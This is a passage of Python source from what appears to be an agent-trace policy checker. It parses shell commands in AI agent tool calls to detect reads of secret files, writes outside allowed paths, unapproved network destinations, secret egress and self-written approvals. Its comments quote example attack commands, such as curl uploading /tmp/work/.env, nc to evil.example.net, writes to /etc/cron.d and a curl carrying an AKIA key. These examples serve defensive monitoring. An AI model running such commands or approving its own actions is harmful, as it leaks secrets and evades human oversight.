            # `git -C /tmp/work push ...`: the flag's value is not the subcommand
            expecting_value = False
            continue
        if not bare or bare == "git":
            continue
        if bare.startswith("-"):
            expecting_value = bare in GIT_FLAGS_WITH_A_VALUE
            continue
        return bare in GIT_SEND_SUBCOMMANDS
    return False


def command_networks(command: str, tokens=None) -> list:
    """(destination, client) for each host a command sends to, once each."""
    found = []
    seen = set()
    tokens = _tokens_for(command) if tokens is None else tokens
    git_sends = _git_sends(tokens)
    client = ""
    decided = False
    for token in tokens:
        bare = token.strip("'\"")
        if bare in COMMAND_SEPARATORS:
            client, decided = "", False
            continue
        if bare in COMMAND_PREFIXES:
            continue
        if not decided:
            decided = True
            if bare in NETWORK_CLIENTS:
                client = bare
            continue
        if not client or bare.startswith("-"):
            continue
        if client == "git" and not git_sends:
            continue
        if bare.startswith("@"):
            # `curl -d @/tmp/work/.env` uploads that file: the path is a payload, not a host, and
            # reading it as one reported PRM-005 "outside the declared domains" for a path
            continue
        candidate = bare
        if "://" in candidate:
            scheme = candidate.split("://", 1)[0].lower()
            if scheme not in NETWORK_SCHEMES:
                # `curl file:///tmp/work/.env` reads a local file: the read rule reports that, and
                # calling the URL a destination reported "file:///tmp/work/.env is not in the
                # declared domains", which is a finding about the wrong thing
                continue
            destination = candidate
        elif "@" in candidate and "." in candidate.split("@")[-1]:
            destination = candidate.split("@")[-1]
        elif "." in candidate and "/" not in candidate:
            # a bare host: `nc evil.example.net 443` and `ssh host.example.org` name no scheme
            destination = candidate
        else:
            continue
        destination = destination.rstrip("/")
        if destination and destination not in seen:
            seen.add(destination)
            found.append((destination, client))
    return found


# The patterns the shell reader runs once per command, compiled once. Every one of them was a string
# passed to re.match or re.finditer at the call site, which costs a cache lookup per call: 9,934 of
# them over 2,000 shell commands, measured 2027-01-01.
SPLIT_WHITESPACE = re.compile(r"\s+")
ENV_ASSIGNMENT = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
WINDOWS_DRIVE = re.compile(r"^[A-Za-z]:/")
SINGLE_QUOTED = re.compile(r"'[^']*'")
DOLLAR_SUBSTITUTION = re.compile(r"\$\(([^()]*)\)")
BACKTICK_SUBSTITUTION = re.compile(r"`([^`]*)`")
HEREDOC_START = re.compile(r"<<-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\1")
REDIRECT = re.compile(r"(?:^|[\s;|&(])(?:[0-9]+)?(>>?|>\|)\s*([^\s;|&)]+)")


@lru_cache(maxsize=1024)
def _without_heredoc_bodies_cached(tokens: tuple) -> tuple:
    return tuple(_strip_heredoc_bodies(list(tokens)))


def _without_heredoc_bodies(tokens) -> list:
    """The command's tokens with heredoc bodies removed: a body is data, not a command line.

    `cat <<EOF` followed by a line mentioning /tmp/work/.env was read as `cat` reading the file.

    The write reader and the read reader both need the stripped tokens for the same command, so the
    strip runs twice per shell call on every trace - measured 2027-01-01 at 12 ms of 87 ms over 2,000
    commands, the second largest cost after the readers themselves. The result is a pure function of
    the token list, so it is cached: the tuple is the key, the cache is bounded, and a repeated
    command in one trace (a retry storm is the case that matters) costs nothing the second time.
    """
    if isinstance(tokens, tuple):
        return list(_without_heredoc_bodies_cached(tokens))
    return list(_without_heredoc_bodies_cached(tuple(tokens)))


def _strip_heredoc_bodies(tokens) -> list:
    """The strip itself, without the cache: kept separate so the cached wrapper stays one line."""
    kept = []
    index = 0
    while index < len(tokens):
        bare = tokens[index].strip("'\"")
        kept.append(tokens[index])
        if bare.startswith("<<") and not bare.startswith("<<<"):
            delimiter = ""
            if bare == "<<" and index + 1 < len(tokens):
                delimiter = tokens[index + 1].strip("'\"")
                kept.append(tokens[index + 1])
                index += 1
            elif len(bare) > 2:
                delimiter = bare[2:].strip("-").strip("'\"")
            if delimiter:
                index += 1
                while index < len(tokens) and tokens[index].strip("'\"") != delimiter:
                    index += 1
                continue
        index += 1
    return kept


def command_substitutions(command: str) -> list:
    """The command strings this command runs in `$(...)` or backticks, outside single quotes."""
    literal_free = SINGLE_QUOTED.sub("''", command)
    bodies = [m.group(1) for m in DOLLAR_SUBSTITUTION.finditer(literal_free)]
    bodies += [m.group(1) for m in BACKTICK_SUBSTITUTION.finditer(literal_free)]
    return [body.strip() for body in bodies if body.strip()]


def _archive_destination(tokens, position: int, word: str) -> str:
    """The archive this tar or zip command writes, or '' when it only reads one."""
    words = []
    for token in tokens[position + 1:]:
        bare = token.strip("'\"")
        if bare in COMMAND_SEPARATORS:
            break
        if bare:
            words.append(bare)
    if word == "zip":
        for bare in words:
            if not bare.startswith("-"):
                return bare
        return ""
    # tar: a bundled flag carries the mode and the archive together (`czf`, `-cf`), and the
    # archive is the word after it. `xf` extracts, `tf` lists: both read the archive, and an
    # extraction writes into the working directory, not to a path this command names.
    creates = False
    for bare in words:
        if bare in ("--create", "--append", "--update"):
            creates = True
        elif bare.startswith("--file="):
            continue
        elif not bare.startswith("--"):
            letters = bare[1:] if bare.startswith("-") else bare
            if letters and len(letters) <= 6 and set(letters) <= TAR_LETTERS:
                if any(m in letters for m in "cru") and "x" not in letters:
                    creates = True
    if not creates:
        return ""
    for index, bare in enumerate(words):
        if bare.startswith("--file="):
            return bare.split("=", 1)[1]
        letters = bare[1:] if bare.startswith("-") else bare
        if letters and "f" in letters and set(letters) <= TAR_LETTERS and index + 1 < len(words):
            return words[index + 1]
    return ""


def _edits_in_place(flag: str) -> bool:
    """Whether this flag tells an editor to write its input back."""
    if flag.startswith("--in-place"):
        return True
    # -i, -i.bak, -ni: a short bundle carrying i is an in-place edit; --long flags are not
    return flag.startswith("-") and not flag.startswith("--") and "i" in flag[1:]


def _masked_command(command: str) -> str:
    """The command with quoted text and heredoc bodies overwritten by X, length preserved.

    A redirect is found by looking at the command as the shell sees it: `echo "a > b"` is text and
    `echo 'x > /etc/cron.d/y'` is text, while `echo x > /etc/cron.d/y` writes a file. Overwriting
    rather than deleting keeps every offset, so a path found in the masked command can be read out
    of the original at the same place.
    """
    out = list(command)
    quote = ""
    for index, char in enumerate(command):
        if quote:
            if char == quote:
                quote = ""
            else:
                out[index] = "X"
        elif char in ("'", '"'):
            quote = char
    masked = "".join(out)
    for match in HEREDOC_START.finditer(masked):
        delimiter = match.group(2)
        # the body starts on the line after the operator: `cat <<EOF > /etc/cron.d/y` writes the
        # file on the same line the heredoc opens, and that redirect is not part of the body
        newline = masked.find("\n", match.end())
        body_start = len(masked) if newline == -1 else newline + 1
        body_end = len(masked)
        for line_match in re.finditer(r"(?m)^[ \t]*" + re.escape(delimiter) + r"[ \t]*$", masked[body_start:]):
            body_end = body_start + line_match.start()
            break
        masked = masked[:body_start] + "X" * (body_end - body_start) + masked[body_end:]
    return masked


def _shell_program(tokens, position: int) -> str:
    """The program string a shell runs, from the tokens after `sh -c` (or `-lc`, `-ec`)."""
    index = position + 1
    while index < len(tokens):
        bare = tokens[index].strip("'\"")
        if bare.startswith("-") and "c" in bare and not bare.startswith("--"):
            return " ".join(tokens[index + 1:]).strip().strip("'\"")
        if not bare.startswith("-"):
            break
        index += 1
    return ""


def command_redirects(command: str) -> list:
    """(path, writer) for each path an output redirect writes, once each."""
    masked = _masked_for(command)
    found = []
    seen = set()
    for match in REDIRECT.finditer(masked):
        start, end = match.span(2)
        destination = command[start:end].strip()
        if not destination or destination.startswith("&"):
            continue
        candidate = normalise_path(destination)
        if candidate and candidate not in DISCARDED_DESTINATIONS and candidate not in seen:
            seen.add(candidate)
            found.append((candidate, "redirect", False))
    return found


@lru_cache(maxsize=4096)
def _tokens_for(command: str) -> tuple:
    return tuple(command_tokens(command))


@lru_cache(maxsize=4096)
def _stripped_for(command: str) -> tuple:
    return tuple(_without_heredoc_bodies(list(_tokens_for(command))))


@lru_cache(maxsize=4096)
def _substitutions_for(command: str) -> tuple:
    return tuple(command_substitutions(command))


@lru_cache(maxsize=4096)
def _masked_for(command: str) -> str:
    return _masked_command(command)


def command_writes(command: str, tokens=None, depth: int = 0) -> list:
    """(path token, writer) for each destination a command writes, once each."""
    found = []
    seen = set()
    # a substitution runs a command: `X=$(echo a > /etc/cron.d/y)` writes the file
    for inner in _substitutions_for(command):
        for path_token, writer, is_dir in command_writes(inner, None, depth + 1):
            if path_token not in seen:
                seen.add(path_token)
                found.append((path_token, writer, is_dir))
    for path_token, writer, is_dir in command_downloads(tokens if tokens else command_tokens(command)):
        if path_token not in seen:
            seen.add(path_token)
            found.append((path_token, writer, is_dir))
    for path_token, writer, is_dir in command_redirects(command):
        if path_token not in seen:
            seen.add(path_token)
            found.append((path_token, writer, is_dir))
    tokens = _stripped_for(command) if tokens is None else _without_heredoc_bodies(tokens)
    position = 0
    while position < len(tokens):
        word = tokens[position].strip("'\"")
        # an output redirect writes the path it names, whatever command is in front of it
        # a shell runs the program string that follows -c, and that program is where the write is
        if word in SHELL_WORDS and depth == 0:
            program = _shell_program(tokens, position)
            if program:
                for path_token, writer, is_dir in command_writes(program, None, depth + 1):
                    if path_token not in seen:
                        seen.add(path_token)
                        found.append((path_token, writer, is_dir))
                return found
        if word in DELETE_COMMANDS:
            for token in tokens[position + 1:]:
                argument = token.strip("'\"")
                if argument in COMMAND_SEPARATORS:
                    break
                if not argument or argument.startswith("-"):
                    continue
                candidate = normalise_path(argument)
                if candidate and candidate not in seen:
                    seen.add(candidate)
                    found.append((candidate, word, False))
            position += 1
            continue
        if word == "find" and "-delete" in [t.strip("'\"") for t in tokens[position + 1:]]:
            # `find /etc -name '*.conf' -delete` deletes what it finds: the paths it searches are the
            # words before its first flag, and they are the ones a write policy can judge
            for token in tokens[position + 1:]:
                argument = token.strip("'\"")
                if argument.startswith("-"):
                    break
                candidate = normalise_path(argument)
                if candidate and candidate not in seen:
                    seen.add(candidate)
                    found.append((candidate, "find", True))
            position += 1
            continue
        if word in ARCHIVE_COMMANDS:
            archive = _archive_destination(tokens, position, word)
            if archive:
                candidate = normalise_path(archive)
                if candidate and candidate not in seen:
                    seen.add(candidate)
                    found.append((candidate, word, False))
            position += 1
            continue
        if word in IN_PLACE_EDITORS or word in MODE_COMMANDS:
            arguments, flags = [], []
            cursor = position + 1
            while cursor < len(tokens):
                argument = tokens[cursor].strip("'\"")
                if argument in COMMAND_SEPARATORS:
                    break
                if argument.startswith("-") and argument != "-":
                    flags.append(argument)
                elif argument:
                    arguments.append(argument)
                cursor += 1
            destinations = []
            if word in MODE_COMMANDS:
                # the mode or the owner is the first argument; the files follow it
                destinations = arguments[1:]
            elif any(_edits_in_place(flag) for flag in flags):
                # the script comes first; the files it is applied to follow
                destinations = arguments[1:]
            for candidate_text in destinations:
                candidate = normalise_path(candidate_text)
                if candidate and candidate not in seen:
                    seen.add(candidate)
                    found.append((candidate, word, False))
            position = cursor
            continue
        if word not in WRITE_COMMANDS:
            position += 1
            continue
        arguments = []
        cursor = position + 1
        while cursor < len(tokens):
            argument = tokens[cursor].strip("'\"")
            if argument in COMMAND_SEPARATORS:
                break
            if not argument.startswith("-") and argument:
                arguments.append(argument)
            cursor += 1
        destinations = []
        if word == "dd":
            destinations = [a[3:] for a in arguments if a.startswith("of=")]
        elif word in WRITE_ALL_ARGS:
            destinations = arguments
        elif arguments:
            destinations = [arguments[-1]]
        for candidate_text in destinations:
            # `cp x /tmp/work/` writes a file *inside* the directory, so the write that has to be
            # allowed is /tmp/work/<name>; comparing the directory itself fired on a destination
            # that was inside the declared root.
            is_dir = candidate_text.endswith("/") or candidate_text.endswith(os.sep)
            candidate = normalise_path(candidate_text)
            if candidate and candidate not in seen:
                seen.add(candidate)
                found.append((candidate, word, is_dir))
        position = cursor
    return found


def command_reads(command: str, read_deny: list, depth: int = 0, tokens=None) -> list:
    """(path token, reader) for each denied path a command reads, once each."""
    found = []
    seen = set()
    reader = ""
    word_client = ""  # the command word, when it is a network client that may upload a file
    decided = False   # the command word of this segment has been seen
    if True:
        # `echo $(cat /tmp/work/.env)` and `echo `cat /tmp/work/.env`` run the inner command: the
        # outer word is `echo`, which reads nothing, so the substitution has to be read as its own
        # command. Single quotes are literal, so they are dropped first.
        for inner in _substitutions_for(command):
            for path_token, inner_reader in command_reads(inner, read_deny, depth + 1):
                if path_token not in seen:
                    seen.add(path_token)
                    found.append((path_token, inner_reader))
    tokens = command_tokens(command) if tokens is None else tokens
    tokens = _without_heredoc_bodies(tokens)
    for position, token in enumerate(tokens):
        bare = token.strip("'\"")
        if bare in COMMAND_SEPARATORS:
            reader, decided, word_client = "", False, ""
            continue
        if bare in COMMAND_PREFIXES:
            continue
        # `FOO=1 cat /tmp/work/.env` and `env FOO=1 cat ...`: an assignment is not the command word,
        # and reading it as one made everything after it invisible
        if not decided and ENV_ASSIGNMENT.match(bare):
            continue
        # an input redirection is read by the shell itself, whatever the command is: `tee out <
        # /tmp/work/.env` reads the file with `tee` nowhere near it
        if bare.startswith("<") and not bare.startswith("<<") and not bare.startswith("<("):
            path_text = bare.lstrip("<")
            if not path_text and position + 1 < len(tokens):
                path_text = tokens[position + 1].strip("'\"")
            candidate = normalise_path(path_text.lstrip("<"))
            if candidate and candidate not in seen and any_match_str(read_deny, candidate, ignore_case=True):
                seen.add(candidate)
                found.append((candidate, "redirect"))
            continue
        if not decided:
            # the first word of a command, or of a pipeline segment, is the command word: if it is
            # not a reader, nothing later in the segment is a reader either. Without this,
            # `echo "cat /tmp/work/.env"` read as `cat` reading the file - the first word is the
            # one that decides, and `echo` is not a reader.
            decided = True
            word_client = bare if bare in NETWORK_CLIENTS else ""
            if bare in READ_COMMANDS or bare in SHELL_WORDS:
                # a shell is a reader by proxy: it runs the program string that follows -c
                reader = bare
            continue
        if not reader and word_client:
            # a network client reads the file it uploads: `curl -T /tmp/work/.env host` and
            # `curl -d @/tmp/work/.env host` both hand the file's bytes to the request, and neither
            # was read at all
            uploaded = ""
            if bare.startswith("@") and len(bare) > 1:
                uploaded = bare[1:]
            elif position and tokens[position - 1].strip("'\"") in ("-T", "--upload-file"):
                uploaded = bare
            if uploaded:
                candidate = normalise_path(uploaded)
                if candidate and candidate not in seen and any_match_str(read_deny, candidate, ignore_case=True):
                    seen.add(candidate)
                    found.append((candidate, word_client))
            continue
        if not reader:
            # the segment's command word is not a reader, so nothing in it is being read
            continue
        if reader in SHELL_WORDS and bare == "-c" and depth == 0:
            # the program the shell will run: the next token, quotes stripped, parsed as a command
            program = " ".join(tokens[position + 1:]).strip().strip("'\"")
            if program:
                for path_token, inner_reader in command_reads(program, read_deny, depth + 1):
                    if path_token not in seen:
                        seen.add(path_token)
                        found.append((path_token, inner_reader))
            return found
        if bare.startswith("-"):
            continue
        # a redirect glues the operator to the path: `cat </tmp/work/.env` is a read of the file,
        # and the token that carries it is `<` plus the path
        bare = bare.lstrip("<")
        candidate = normalise_path(bare)
        if not candidate or candidate in seen:
            continue
        if any_match_str(read_deny, candidate, ignore_case=True):
            seen.add(candidate)
            found.append((candidate, reader))
    return found


def verify(policy: dict, events) -> list:
    declared = policy.get("declared") if isinstance(policy, dict) else {}
    if not isinstance(declared, dict):
        declared = {}
    tools_cfg = declared.get("tools") or {}
    if not isinstance(tools_cfg, dict):
        tools_cfg = {}
    allow = tools_cfg.get("allow")
    deny = {str(t).lower() for t in (tools_cfg.get("deny") or [])}
    # A policy may name which tools write, read, reach the network or send data
    # out. Without that, the tool's name is the only clue available, and a tool
    # called edit_file or apply_patch would slip past the write check.
    declared_write = {str(t).lower() for t in (tools_cfg.get("write") or [])}
    declared_network = {str(t).lower() for t in (tools_cfg.get("network") or [])}
    declared_outbound = {str(t).lower() for t in (tools_cfg.get("outbound") or [])}
    network_tools = NETWORK_TOOLS | declared_network
    outbound_tools = OUTBOUND_TOOLS | declared_outbound
    paths_cfg = declared.get("paths") if isinstance(declared.get("paths"), dict) else {}
    net_cfg = declared.get("network") if isinstance(declared.get("network"), dict) else {}
    limits = declared.get("limits") if isinstance(declared.get("limits"), dict) else {}
    approvals = {str(t).lower() for t in (declared.get("require_approval") or [])}
    data_cfg = declared.get("data") if isinstance(declared.get("data"), dict) else {}
    allow_lower = [str(t).lower() for t in allow] if isinstance(allow, list) else None
    # The policy is the same for every event, so anything derived from it belongs out
    # here: the domain list was rebuilt and lowered once per event, and the path lists
    # were turned into strings again on every match.
    allow_domains = net_cfg.get("allow_domains")
    allow_domains_lower = ({str(d).lower() for d in allow_domains}
                           if allow_domains is not None else None)
    write_allow = ([str(p) for p in paths_cfg.get("write_allow")]
                   if paths_cfg.get("write_allow") is not None else None)
    read_deny = ([str(p) for p in paths_cfg.get("read_deny")]
                 if paths_cfg.get("read_deny") is not None else None)

    # An approval covers one agent, in one evidence file, from the moment it is
    # recorded onward. It is not a global "this tool is fine" switch: an agent
    # cannot borrow another agent's approval, and an approval that arrives after
    # the call does not travel backwards in time.
    max_repeats = limits.get("max_repeats")
    approved = set()
    self_approved = set()
    scopes = {}
    violations = []
    tool_calls = {}
    outbound = {}
    last_signature = {}
    run_length = {}
    last_call = {}
    last_outbound = {}

    for event in events:
        # the same agent spelled "A", "a" and "A " is one agent with one budget:
        # counting the spellings separately let five calls pass a budget of two
        agent_name = event["agent"]
        # the same agent on the same evidence file is one scope, and a trace repeats it
        # thousands of times: the strip and casefold ran per event and now run per spelling
        scope_key = (event.get("source") or event["file"], agent_name)
        scope = scopes.get(scope_key)
        if scope is None:
            scope = (scope_key[0], str(agent_name).strip().casefold())
            scopes[scope_key] = scope
        if event["type"] == "approval":
            approved_tool = (event["tool"] or event["text"]).strip().casefold()
            if str(event.get("role") or "").strip().casefold() in AGENT_ROLES:
                # the agent approving its own write is not an approval: the record says the model
                # said yes, and the rule exists so that a person did
                self_approved.add((scope, approved_tool))
            else:
                approved.add((scope, approved_tool))
            continue
        if event["type"] != "tool_call":
            continue
        tool = event["tool"]
        # what the checks compare: the name as the policy means it, not as the evidence spelled it
        tool_key = tool.casefold()
        agent = event["agent"]
        tool_calls[scope] = tool_calls.get(scope, 0) + 1
        last_call[scope] = event

        def add(check, detail, evidence):
            violations.append(
                {
                    "check": check,
                    "title": CHECKS[check]["title"],
                    "severity": CHECKS[check]["severity"],
                    "agent": agent,
                    "event": event["i"],
                    "tool": tool,
                    "detail": detail,
                    "evidence": brief(evidence, 200),
                }
            )

        if tool_key in deny:
            add("PRM-002", f"{brief(tool)} is denied by the policy", event["args"] or event["text"])
        elif allow_lower is not None and tool_key not in allow_lower:
            add("PRM-001", f"{brief(tool)} is not in the declared allow list", event["args"] or event["text"])

        if event["path"]:
            if tool_key in declared_write or tool_key.startswith("write") or tool_key in {"save", "put_file", "append", "edit"}:
                if write_allow is not None and not any_match_str(write_allow, event["path"]):
                    detail = f"write to {brief(event['path'])} outside declared paths"
                    boundary = declared_root_named(event["path"], write_allow)
                    if boundary:
                        detail += f"; {boundary} covers the files under that root, not the root itself"
                    add("PRM-003", detail, event["path"])
            if read_deny is not None and any_match_str(read_deny, event["path"], ignore_case=True):
                add("PRM-004", f"read of forbidden path {brief(event['path'])}", event["path"])

        # A command that reads a denied path is a read of a denied path, and it was the one shape
        # this check could not see: a policy that allows `shell` and denies `**/.env` says "run
        # commands, never touch my secrets", and `cat /tmp/work/.env` fired nothing at all. The
        # tool rule cannot cover it, because the policy allows the tool.
        #
        # The shape this reads is narrow on purpose. A token is taken as the path only when the
        # command word before it is a reader and the token is a standalone argument:
        # `echo "cat /tmp/work/.env"` names no reader, a comment has no command word, `ls` and
        # `test` do not read the bytes, a glob does not resolve to the pattern's spelling, and a
        # path inside a quoted program (`sh -c "cat ..."`) is not a standalone token. Those are
        # misses, listed in docs/CHECKS.md rather than papered over: a check that fired on every
        # mention of a denied path would be turned off by the first person who hit it.
        command = command_of(event["args"]) if executes_a_command(event) else ""
        tokens = command_tokens(command) if command else None
        # one scan of the destinations per event: PRM-005 and PRM-009 both need them
        destinations = command_networks(command, tokens) if command else []
        if command and write_allow is not None:
            # The mirror of the read rule: a policy that allows `shell` and declares write_allow
            # says "run commands, write only here", and `cp /tmp/x /etc/cron.d/y` fired nothing,
            # because a shell call is not a write tool. The destination is what a write check can
            # name: the last argument for cp/mv/ln/install, every argument for tee/touch/mkdir,
            # and `of=` for dd. A source path is a read question and is left to PRM-004.
            for path_token, writer, is_dir in command_writes(command, tokens):
                probe = path_token + "/x" if is_dir else path_token
                if not any_match_str(write_allow, probe):
                    detail = f"write to {brief(path_token)} outside declared paths by {brief(writer)} in a command"
                    boundary = declared_root_named(path_token, write_allow)
                    if boundary:
                        detail += f"; {boundary} covers the files under that root, not the root itself"
                    add("PRM-003", detail, path_token)
        if read_deny is not None:
            if command:
                for path_token, reader in command_reads(command, read_deny, tokens=tokens):
                    add("PRM-004",
                        f"read of forbidden path {brief(path_token)} by {brief(reader)} in a command",
                        path_token)

        if command:
            # a command's destination is the host a client word is given, not any URL its text
            # mentions: `echo https://x/` names a link, `curl https://x/` sends to it
            if allow_domains_lower is not None:
                for destination, client in destinations:
                    host = host_of(destination) or destination
                    if host not in allow_domains_lower:
                        add("PRM-005",
                            f"{brief(host)} is not in the declared domains ({brief(client)} in a command)",
                            destination)
        elif event["domain"] and names_a_network(tool_key, network_tools, outbound_tools):
            # A URL in the arguments is not a destination unless the call goes somewhere: a
            # `read_file` whose content quotes a link, or a `write_file` writing a page that
            # mentions one, fired PRM-005 for a request that never happened.
            if allow_domains_lower is not None and event["domain"] not in allow_domains_lower:
                add("PRM-005", f"{brief(event['domain'])} is not in the declared domains", event["url"])

        sends_from_a_command = bool(command) and executes_a_command(event) and command_sends(command, tokens)
        if tool_key in outbound_tools or sends_from_a_command:
            outbound[scope] = outbound.get(scope, 0) + 1
            last_outbound[scope] = event

        if tool_key in approvals and (scope, tool_key) not in approved:
            # a trace that carries an approval the agent wrote itself is not a trace with no
            # approval, and the sentence has to say which of the two the reader has
            detail = (f"{brief(tool)} needs an approval and the only one recorded was written by the agent itself"
                      if (scope, tool_key) in self_approved
                      else f"{brief(tool)} needs an approval and none was recorded for this agent before the call")
            add("PRM-008", detail, event["args"] or event["text"])

        if isinstance(max_repeats, int) and not isinstance(max_repeats, bool) and max_repeats >= 1:
            # a retry storm is the same call, with the same arguments, in a row:
            # a loop that keeps trying, not an agent that reads five files
            signature = (tool_key, event["args"] or event["text"])
            if last_signature.get(scope) == signature:
                run_length[scope] = run_length.get(scope, 1) + 1
            else:
                run_length[scope] = 1
            last_signature[scope] = signature
            if run_length[scope] == max_repeats + 1:
                add("PRM-010", f"{tool} called {run_length[scope]} times in a row with the same arguments, "
                               f"against a declared limit of {max_repeats}", event["args"] or event["text"])

        if data_cfg.get("forbid_secret_egress"):
            egress = tool_key in outbound_tools | network_tools
            if not egress and command:
                # a shell call carrying a secret to a host is egress too: the tool is allowed and
                # the payload is what matters, and `curl -H "Authorization: AKIA..."` fired
                # nothing before this because `shell` is not an outbound tool
                egress = bool(destinations)
            if egress and secret_shaped(event["args"] or event["text"]):
                add("PRM-009", "secret-shaped string in an egress call", event["args"] or event["text"])

    # Budgets are per agent per evidence file, the same scope an approval has: two
    # agents sharing a trace do not share a budget, and a directory of sessions is
    # a week of runs rather than one very long one.
    for (file_index, agent), count in tool_calls.items():
        budget = limits.get("max_tool_calls")
        if budget is not None and count > int(budget):
            last = last_call[(file_index, agent)]
            violations.append(
                {
                    "check": "PRM-006",
                    "title": CHECKS["PRM-006"]["title"],
                    "severity": CHECKS["PRM-006"]["severity"],
                    "agent": agent,
                    "event": last["i"],
                    "tool": last["tool"],
                    "detail": f"{count} tool calls by this agent against a budget of {budget}",
                    "evidence": f"tool_calls={count} agent={agent}",
                }
            )
    for (file_index, agent), count in outbound.items():
        budget = limits.get("max_outbound")
        if budget is not None and count > int(budget):
            last = last_outbound[(file_index, agent)]
            violations.append(
                {
                    "check": "PRM-007",
                    "title": CHECKS["PRM-007"]["title"],
                    "severity": CHECKS["PRM-007"]["severity"],
                    "agent": agent,
                    "event": last["i"],
                    "tool": last["tool"],
                    "detail": f"{count} outbound calls by this agent against a budget of {budget}",
                    "evidence": f"outbound={count} agent={agent}",
                }
            )

    violations.sort(key=lambda v: (v["event"], v["check"], v["agent"]))
    return violations


# The fields the evidence digest covers, in a fixed order. A list rather than a sorted dict
# because sorting a dict per event cost 108.6 ms per 20,000 events and this costs 56.8 ms for
# the same guarantee (both measured 2026-12-29 on this container; a comment that states a number
# rots like a fixture, so the date travels with it): the values are still JSON-encoded, so 1 and "1" stay different, and the
# order is named here rather than negotiated per event. A test keeps it in step with normalise,
# so a field added to the reader cannot silently fall outside the hash.
# What the digest covers, field by field, and why each one is in it. The rule the list encodes:
# the digest covers what the evidence said, and nothing about how it was stored. A field that is
# about layout rather than content stays out, because the same evidence filed two ways is the same
# evidence and must not have two hashes.
DIGEST_FIELDS = (
    "i",       # the order the events were read in: two traces that say the same things in a
               # different order are different evidence
    "ts",      # when the event says it happened
    "agent",   # which agent the event is about
    "type",    # message, tool_call or approval
    "role",    # who produced it
    "tool",    # the tool a call names
    "text",    # what a message said
    "args",    # the arguments a call ran with
    "result",  # what the call returned
    "url",     # where a call reached
    "path",    # what a call touched
    "domain",  # the host, derived from the url
)
# Left out on purpose: `source`, the label the tool writes to say which file an event came from,
# and `file`, its position in the list of files read. Both are facts about how the evidence was
# filed. They were in the digest until 1.8.0, and the cost was that a directory of three sessions
# and its ingested single file - the same events, in the same order, saying the same things - had
# two report hashes. `i` still tells two identical events apart by their position, so nothing the
# evidence said is lost by leaving the file's name and number out.


def compact_file_indexes(events) -> list:
    """The same events with file numbers renumbered in the order their files produced them.

    The number is a position in the list of files that were read, not a fact about the trace:
    a report written from a directory that also held the report itself numbers its events from
    1, and the same evidence read again once that file is gone numbers them from 0. It says
    where an event came from, not what it said, and the export's question - is this the evidence
    the report is about - is about what it said.
    """
    order = {}
    for event in events:
        key = event.get("file", 0)
        if key not in order:
            order[key] = len(order)
    renumbered = []
    for event in events:
        copy = dict(event)
        copy["file"] = order.get(event.get("file", 0), 0)
        renumbered.append(copy)
    return renumbered


def evidence_digest(events) -> str:
    """One hash for the evidence the report is about.

    Over the normalised events, not the bytes: the same trace saved as UTF-8 and as UTF-16 is
    the same evidence and has to keep the same report hash (FACTS 5c). Sorted keys and one
    event per line, so the digest depends on what was read and nothing about how it was laid
    out on disk.

    The fields it covers, and the fields it leaves out, are listed beside DIGEST_FIELDS with a
    reason for each. The rule is that the digest covers what the evidence said: `source` and
    `file` are how the evidence was filed, so they stay out, and a directory of sessions and its
    ingested single file hash the same because they say the same things in the same order.
    """
    body = "\n".join(json.dumps([e.get(field, "") for field in DIGEST_FIELDS]) for e in events)
    return hashlib.sha256(body.encode()).hexdigest()


def build_report(policy: dict, files, events, violations, errors=None, warnings=None,
                 not_modelled=None, unclassified=None) -> dict:
    """A report with no clock in it, so the same input hashes the same way."""
    by_check = {}
    for v in violations:
        by_check[v["check"]] = by_check.get(v["check"], 0) + 1
    body = {
        "tool": f"pramana {VERSION}",
        "policy": {
            "id": policy.get("id"),
            "sha256": hashlib.sha256(json.dumps(policy, sort_keys=True).encode()).hexdigest(),
            "warnings": list(warnings or []),
        },
        "evidence": {
            "files": len(files),
            "events": len(events),
            "parse_errors": list(errors or []),
            "complete": not errors,
            "order": "timestamp" if events and all(parse_ts(e.get("ts")) is not None for e in events) else "file",
            # What the report is about, so the hash is a statement about this evidence and not
            # only about its size. Without it two different traces that broke the same clauses
            # produced a byte-identical report: the hash proved what the verdict was, not what
            # it was a verdict on, and a report handed to someone as proof of a run could have
            # been produced from any trace with the same violations.
            "sha256": evidence_digest(events),
            # what the reader could not classify (a partial read), and what it classified as
            # something other than a tool call (a complete read of records that are not calls).
            # Both are in the hash: a reader comparing two reports must see the difference.
            **({"not_modelled": not_modelled} if not_modelled else {}),
            **({"unclassified": unclassified} if unclassified else {}),
        },
        # "within-policy" is a claim about what this tool saw, and it may only make it when it saw
        # everything it was given: a document holding records the reader could not classify is a
        # partial read, and a partial read does not borrow the word clean
        # partial outranks empty: a file that held records the reader could not read or classify is
        # not a file that held nothing, and the two want different sentences from the reader
        "verdict": ("partial evidence" if (errors or unclassified) else
                    ("no-evidence" if not events else
                     ("drift" if violations else "within-policy"))),
        "counts": {"violations": len(violations), "by_check": by_check},
        "violations": violations,
    }
    canonical = json.dumps(body, sort_keys=True, separators=(",", ":"))
    body["report_sha256"] = hashlib.sha256(canonical.encode()).hexdigest()
    return body


# ---------------------------------------------------------------------------
# OpenTelemetry ingest
# ---------------------------------------------------------------------------

OTEL_TOOL = "execute_tool"


def _otel_value(value):
    """OTLP JSON wraps every attribute value in an AnyValue object."""
    if not isinstance(value, dict):
        return value
    for key in ("stringValue", "boolValue", "intValue", "doubleValue"):
        if key in value:
            return value[key]
    if "arrayValue" in value:
        return [_otel_value(v) for v in value["arrayValue"].get("values", [])]
    if "kvlistValue" in value:
        return {kv.get("key"): _otel_value(kv.get("value")) for kv in value["kvlistValue"].get("values", [])}
    return value


def _otel_attributes(raw):
    """Attributes arrive as a list of {key, value} pairs, or already as a map."""
    if isinstance(raw, dict):
        return {k: _otel_value(v) for k, v in raw.items()}
    out = {}
    for item in raw or []:
        if isinstance(item, dict) and "key" in item:
            out[str(item["key"])] = _otel_value(item.get("value"))
    return out


def as_list(value) -> list:
    """A value that should be a list, or [] when a malformed document put something else there.

    `for span in doc.get("spans") or []` raises TypeError when the export holds a number or a
    string where a list belongs, and a traceback is not a verdict: it tells the reader the tool
    is broken when the answer is that their export is. A document shaped like that is read as
    holding no spans, which is what a parser can honestly say about it.
    """
    return value if isinstance(value, list) else []


def _otel_spans(doc):
    """Every (resource attributes, span) pair in an OTLP JSON export or a span list."""
    spans = []
    if isinstance(doc, list):
        for item in doc:
            if not isinstance(item, dict):
                continue
            if "resourceSpans" in item:
                spans.extend(_otel_spans(item))
            elif "name" in item or "attributes" in item:
                spans.append(({}, item))
        return spans
    if not isinstance(doc, dict):
